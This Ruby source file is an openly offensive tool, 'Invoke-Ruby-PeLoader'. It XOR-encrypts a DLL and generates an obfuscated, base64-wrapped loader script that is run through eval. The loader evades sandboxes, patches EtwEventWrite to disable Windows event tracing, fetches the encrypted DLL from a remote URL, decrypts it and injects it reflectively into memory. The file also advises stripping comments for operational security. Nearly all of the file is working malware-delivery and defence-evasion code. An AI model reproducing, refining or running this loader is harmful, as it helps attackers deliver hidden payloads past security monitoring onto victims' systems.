# =========================================================================================================================================================
# 'Invoke-Ruby-PeLoader' allows to generate an encrypted version of your offensive PE file (dll) along with an obfuscated Ruby script that will download, 
# decrypt and execute it in-memory.
# Author: https://github.com/JFR-C / GNU General Public License v3.0
# =========================================================================================================================================================
# Features: 
# > Reflective PE (Dll) injection (using the MemoryModule C library)
# > PE (Dll) encryption (XOR)
# > Script obfuscation (function and variable names are randomized + multiple encoding layer)
# > ETW bypass in user-mode (patching method / EtwEventWrite function)
# > Basic sandbox detection and evasion (Terminates execution if a 'sleep acceleration' is detected)
# OPSEC advice: remove all existing comments in this script before generating your obfuscated shellcode loader.
# =========================================================================================================================================================
# Usage (example):
# + C:\path\Ruby-3.10.4> Ruby.exe Invoke-Ruby-PeLoader.rb "path_to_file.dll" "path_to_output_obfuscated_peloader.rb"
# =========================================================================================================================================================

require 'fiddle'
require 'fiddle/import'
require 'securerandom'
require 'base64'

# Exit if no argument
if ARGV.length != 2
  puts "Usage: ruby Invoke-Ruby-PeLoader.rb <path_to_file.dll> <path_to_obfuscated_peloader.rb>"
  exit(1)
end

dll_file_path = ARGV[0]
output_filename = ARGV[1]

# Load the PE file (Dll) and encrypt it 
pe_data = File.binread(dll_file_path)
xor_key = 0xAA
encrypted_data = pe_data.bytes.map { |byte| byte ^ xor_key }.pack("C*")
output_encrypted_dll = "encrypted.dll"

# Write encrypted data to output file
File.open(output_encrypted_dll, "wb") { |f| f.write(encrypted_data) }
puts "[+] The encrypted PE (Dll) has been created: #{output_encrypted_dll}"

# Random name generator function
def random_name(prefix = "var")
  "#{prefix}_#{SecureRandom.hex(4)}"
end

# Randomized names
key_var_name = random_name("key")
enc_var_name = random_name("enc")
dec_var_name = random_name("dec")
addr_var_name = random_name("addr")
loadpe_var_name = random_name("loadpe")
getfunc_var_name = random_name("getfunc")
freepe_var_name = random_name("freepe")
mem_var_name = random_name("mem")
runfunc_var_name = random_name("mem")
e_var_name = random_name("e")
d_var_name = random_name("d")

# Generate the obfuscated shellcode loader script
stub = <<~RUBY

require 'fiddle'
require 'fiddle/import'
require 'open-uri'
require 'securerandom'

# Exit if no argument
# ===================================================
if ARGV.length != 1
  puts "Missing URL!"
  exit(1)
end

# Redirect STDERR to avoid display potential debug and error messages
# =====================================================================
$stderr.reopen(File::NULL)

# Basic sandbox detection check (Sleep timing)
# ============================================
start = Time.now
sleep(10)
elapsed = Time.now - start
if elapsed < 9
  puts "=> Sandbox detected: sleep acceleration"
  exit
end

# ETW Patching in Ruby (x64) for the current process 
# ===================================================
# Load ntdll.dll
ntdll = Fiddle.dlopen('ntdll.dll')

# Get address of EtwEventWrite
get_proc_address = Fiddle::Function.new(
  Fiddle.dlopen('kernel32.dll')['GetProcAddress'],
  [Fiddle::TYPE_VOIDP, Fiddle::TYPE_VOIDP],
  Fiddle::TYPE_VOIDP
)
#{addr_var_name} = get_proc_address.call(ntdll.to_i, Fiddle::Pointer["EtwEventWrite\0"])
raise "Failed to resolve EtwEventWrite" if #{addr_var_name}.to_i == 0

# Change memory protection to allow writing
virtual_protect = Fiddle::Function.new(
  Fiddle.dlopen('kernel32.dll')['VirtualProtect'],
  [Fiddle::TYPE_VOIDP, Fiddle::TYPE_SIZE_T, Fiddle::TYPE_UINT, Fiddle::TYPE_VOIDP],
  Fiddle::TYPE_INT
)
old_protect = Fiddle::Pointer.malloc(Fiddle::SIZEOF_INT)
virtual_protect.call(#{addr_var_name}, 1, 0x40, old_protect)  # PAGE_EXECUTE_READWRITE

# Patch EtwEventWrite with RET (0xC3)
Fiddle::Pointer.new(#{addr_var_name})[0] = 0xC3
# stub = [0x33, 0xC0, 0xC3].pack('C*') # xor eax, eax; ret
# Fiddle::Pointer.new(#{addr_var_name})[0, stub.size] = stub
# puts "=> ETW successfully patched."


# Download the remote encrypted PE (Dll) as binary
# ===================================================
url = ARGV[0]
#{enc_var_name} = URI.open(url, "rb") { |f| f.read }

# Decrypt the PE file
# ======================
#{key_var_name} = 0xAA
#{dec_var_name} = #{enc_var_name}.bytes.map { |byte| byte ^ #{key_var_name} }.pack("C*")

# Load MemoryModule DLL
# ===================================================
path = File.expand_path("MemoryModule.dll")
path = path.encode("UTF-8") # or appropriate encoding
dll = Fiddle.dlopen(path)
#{loadpe_var_name} = Fiddle::Function.new(dll['LoadPEFromMemory'], [Fiddle::TYPE_VOIDP, Fiddle::TYPE_INT], Fiddle::TYPE_VOIDP)
#{getfunc_var_name} = Fiddle::Function.new(dll['GetFunction'], [Fiddle::TYPE_VOIDP, Fiddle::TYPE_VOIDP], Fiddle::TYPE_VOIDP)
#{freepe_var_name} = Fiddle::Function.new(dll['FreePE'], [Fiddle::TYPE_VOIDP], Fiddle::TYPE_VOID)


# Allocate memory and copy PE (Dll file)
# ===================================================
#{mem_var_name} = Fiddle::Pointer.malloc(#{dec_var_name}.bytesize)
#{mem_var_name}[0, #{dec_var_name}.bytesize] = #{dec_var_name}

# Load PE (Dll) from memory
# ===================================================
module_handle = #{loadpe_var_name}.call(#{mem_var_name}, #{dec_var_name}.bytesize)
raise "Failed to load PE" unless module_handle

# Get exported function
# ===================================================
func_name = Fiddle::Pointer["run\0"]
func_ptr = #{getfunc_var_name}.call(module_handle, func_name)
raise "Function not found" unless func_ptr

# Call the function
# ===================================================
#{runfunc_var_name} = Fiddle::Function.new(func_ptr, [], Fiddle::TYPE_VOID)
#{runfunc_var_name}.call

# Free the module
# ===================================================
#{freepe_var_name}.call(module_handle)

RUBY

# script = File.read(output_filename)
# encoded = Base64.strict_encode64(script)
# puts encoded

encoded_stub = Base64.strict_encode64(stub)

# Generate the final version of the obfuscated PE (Dll) loader script
stub2 = <<~RUBY
require 'base64'
#{e_var_name} = "#{encoded_stub}"
#{d_var_name} = Base64.decode64(#{e_var_name})
eval(#{d_var_name})
RUBY

# Create the final version of the obfuscated PE (Dll) loader script file
begin
  File.write(output_filename, stub2)
  puts "[+] The obfuscated loader script has been created: #{output_filename}"
rescue => a
  puts "[!] Failed to write output file: #{a.message}"
end
